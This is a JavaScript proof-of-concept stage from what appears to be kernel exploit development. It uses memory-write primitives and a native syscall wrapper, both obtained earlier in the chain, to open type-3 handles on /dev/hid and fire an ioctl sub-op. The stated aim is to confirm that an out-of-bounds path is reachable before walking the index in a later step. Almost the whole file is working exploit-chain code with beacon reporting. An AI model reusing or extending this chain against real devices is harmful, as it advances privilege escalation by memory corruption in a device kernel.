// Finding 14 UNLOCK — open a TYPE-3 handle (live class table 0x83e309d8) and test whether
// sub-op 2 now RESOLVES the endpoint (reaches the leaf 0x80cf0f30 past the :38 bail).
//
// Prior probes (hid_f14subop2*.js) only opened TYPE-0 handles; the type-0 class table is
// EMPTY on 14.00, so 0x805b0a90 returned null and sub-op 2 bailed (ret 0x0) BEFORE the OOB.
// The handle-open ioctl 0x800c4802 routes by arg[4]=type: type0->0x83e30978 (empty),
// type1->0x83e30918, type3->0x83e309d8 (LIVE: slot[0]=0x00070300, slot[23]=0x0002030e in the
// 13.60 capture). Opening type=3 is UNGATED and device-registers the handle (0x805b0590) into
// the live class's slot array, so sub-op 2's 0x805b0a90 should resolve it.  See
// 14.22/finding-14-type3-unlock.md.
//
// This run opens type=3 for class idx {0,23} (the two live slots) AND a control type=3 class
// idx 5 (expected-empty slot) and fires sub-op 2 with idx=0 (IN BOUNDS -> no OOB; this only
// decides reachability). A subop2_ret that is NO LONGER 0x0 (e.g. a small non-negative count,
// or a different 0x803bxxxx state than the type-0 bail) on class 0 or 23 proves the endpoint
// resolved and the deref ran -> that class is the OOB target for step 4 (walk idx).
// Non-destructive (opens handles, writes 1 byte to /dev/null). Beacons: F14T3 / F14T3SUB.

const F14T3_SYS_OPEN = 0x5;
const F14T3_SYS_WRITE = 0x4;
const F14T3_SYS_IOCTL = 0x36;
const F14T3_HOPEN = 0x800c4802;
const F14T3_SUBOP = 0xc0484851;
const F14T3_TYPE = 3; // <-- the whole point: bind to the LIVE type-3 class table
const F14T3_CLASSES = [0, 23, 5]; // 0,23 = live type-3 slots; 5 = empty-slot control
const F14T3_OUTSZ = 0x200;

function f14t3_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

let f14t3 = null;

function poc_run() {
  const backing = native_context.stage.backing;

  const mkpath = (nm) => {
    const p = malloc(nm.length + 1);
    for (let i = 0; i < nm.length; i++) write8(p + i, nm.charCodeAt(i));
    write8(p + nm.length, 0);
    return p;
  };

  const open_hid = f14t3_syscall(F14T3_SYS_OPEN, [mkpath('/dev/hid'), O_RDWR, 0]);
  open_hid.socket = true; // hid fd -> arg0 of every {fd:true} call
  const open_null = f14t3_syscall(F14T3_SYS_OPEN, [mkpath('/dev/null'), O_RDWR, 0]);

  const scr = malloc(8);
  write64(scr, 0);

  const N = F14T3_CLASSES.length;
  const sArg = [];
  const subcalls = [];
  const hopens = [];
  for (let i = 0; i < N; i++) {
    const c = F14T3_CLASSES[i];

    // sub-op-2 arg (built first so its address is known for store_abs targets)
    const sa = malloc(0x48);
    for (let j = 0; j < 0x48; j += 8) write64(sa + j, 0);
    write8(sa + 0x00, 2); // sub-opcode 2
    write32(sa + 0x04, 0); // handle  (patched from hopen rax)
    write32(sa + 0x08, 0); // count   (patched to 1 from write rax)
    write32(sa + 0x10, 0); // idx = 0 (in bounds; NO OOB)
    const out = malloc(F14T3_OUTSZ);
    for (let j = 0; j < F14T3_OUTSZ; j += 8) write64(out + j, 0);
    write64(sa + 0x40, out);
    sArg.push(sa);

    // type-3 handle-open for this class; store returned id into sa+4
    const ha = malloc(0x10);
    for (let j = 0; j < 0x10; j += 8) write64(ha + j, 0);
    write32(ha + 0x00, c); // class index
    write32(ha + 0x04, F14T3_TYPE); // type 3 <-- live table
    write32(ha + 0x08, 0); // devid
    const hopen = f14t3_syscall(F14T3_SYS_IOCTL, [0, F14T3_HOPEN, ha]);
    hopen.fd = true;
    hopen.store_abs = [sa + 0x04];
    hopens.push(hopen);

    const sub = f14t3_syscall(F14T3_SYS_IOCTL, [0, F14T3_SUBOP, sa]);
    sub.fd = true;
    subcalls.push(sub);
  }

  // write(/dev/null, scr, 1) -> 1; store into every sub-op-2 arg+8 (count), AFTER the handle
  // stores and BEFORE the sub-op-2 calls (count survives an 8-byte handle store).
  const wr = f14t3_syscall(F14T3_SYS_WRITE, [0, scr, 1]);
  open_null.forward = [{ to: wr, arg: 0 }]; // null fd -> write arg0
  wr.store_abs = sArg.map((sa) => sa + 0x08);

  const calls = [open_hid, open_null, ...hopens, wr, ...subcalls];

  f14t3 = {
    open_hid_slot: 1,
    // slots: 0 getpid,1 open_hid,2 open_null,3..3+N-1 hopens, 3+N wr, then subs
    hopen_first_slot: 3,
    sub_first_slot: 3 + N + 1,
    classes: F14T3_CLASSES,
    sArg_off: sArg.map((sa) => sa - backing),
  };
  return calls;
}

function poc_main() {
  if (!f14t3) {
    beacon('F14T3', 'state missing');
    flush_beacons();
    return;
  }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const u32 = (off) => stage_view.getUint32(off, true) >>> 0;
  const fd = slot(f14t3.open_hid_slot);
  beacon('F14T3', `hid_open=${fd} type=${F14T3_TYPE}`);
  flush_beacons();
  if (fd < 0) {
    beacon('F14T3', 'VERDICT hid not open — stop');
    flush_beacons();
    return;
  }

  const N = f14t3.classes.length;
  let resolved = [];
  for (let i = 0; i < N; i++) {
    const c = f14t3.classes[i];
    const hret = slot(f14t3.hopen_first_slot + i);
    const sret = slot(f14t3.sub_first_slot + i);
    const patched_handle = u32(f14t3.sArg_off[i] + 0x04);
    const patched_count = u32(f14t3.sArg_off[i] + 0x08);
    const su = sret >>> 0;
    beacon(
      'F14T3SUB',
      `class=${c} type=3 hopen=0x${(hret >>> 0).toString(16)} ` +
        `arg.handle=0x${patched_handle.toString(16)} arg.count=${patched_count} ` +
        `subop2_ret=0x${su.toString(16)} (int=${sret})`,
    );
    // type-0 baseline was subop2_ret=0x0 (bail at :38, endpoint null). ANYTHING other than a
    // plain 0x0 on class 0/23 means 0x805b0a90 resolved the registered endpoint and the leaf
    // ran -> that class is the OOB target for step 4.
    if (su !== 0x0) resolved.push(`c${c}:ret=0x${su.toString(16)}`);
    flush_beacons();
  }
  beacon(
    'F14T3',
    `VERDICT type3_resolved=[${resolved.join(' ')}] ` +
      `(non-0x0 on class 0 or 23 => type-3 bind registered the endpoint & sub-op 2 reached ` +
      `the deref; walk idx next to fire the OOB. class 5 is the empty-slot control.)`,
  );
  flush_beacons();
}
